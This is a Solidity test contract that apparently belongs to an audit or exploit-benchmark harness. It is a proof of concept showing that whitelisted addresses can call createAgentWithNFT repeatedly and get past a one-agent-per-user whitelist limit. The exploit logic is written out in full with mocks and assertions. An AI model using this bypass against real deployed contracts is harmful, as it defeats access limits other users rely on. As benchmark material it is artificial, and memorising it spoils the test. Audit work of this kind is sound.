// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L09_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker1 = address(0xA11CE1);
    address attacker2 = address(0xA11CE2);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker1);
        _attacker(attacker2);

        // Setup: owner sets NFT contract and whitelists two attacker-controlled EOAs
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address[] memory wl = new address[](2);
        wl[0] = attacker1;
        wl[1] = attacker2;
        blueprint.setWhitelistAddresses(wl);

        // Each whitelisted attacker holds NFTs
        nft.mint(attacker1, 1);
        nft.mint(attacker1, 2);
        nft.mint(attacker2, 3);
        nft.mint(attacker2, 4);

        bytes4 sel = bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)"));

        // Attacker1 creates first agent via createAgentWithNFT (bypassing whitelist one-agent limit)
        vm.prank(attacker1);
        bool ok1 = _bypass(
            "whitelistedCreatesAgentViaNFT",
            address(blueprint),
            abi.encodeWithSelector(sel, keccak256("p1"), "proposal1", address(0), "url1", 1)
        );
        assertTrue(ok1, "first bypass failed");

        // Attacker1 repeats with a second NFT and new projectId
        vm.prank(attacker1);
        bool ok2 = _bypass(
            "whitelistedCreatesSecondAgentViaNFT",
            address(blueprint),
            abi.encodeWithSelector(sel, keccak256("p2"), "proposal2", address(0), "url2", 2)
        );
        assertTrue(ok2, "second bypass failed");

        // Attacker2 also creates an agent via createAgentWithNFT
        vm.prank(attacker2);
        bool ok3 = _bypass(
            "secondWhitelistedCreatesAgentViaNFT",
            address(blueprint),
            abi.encodeWithSelector(sel, keccak256("p3"), "proposal3", address(0), "url3", 3)
        );
        assertTrue(ok3, "third bypass failed");

        // Whitelist status remains Issued, so the one-agent-per-whitelist-user limit was never enforced
        assertTrue(blueprint.isWhitelistUser(attacker1), "attacker1 not whitelisted");
        assertTrue(blueprint.isWhitelistUser(attacker2), "attacker2 not whitelisted");
    }
}
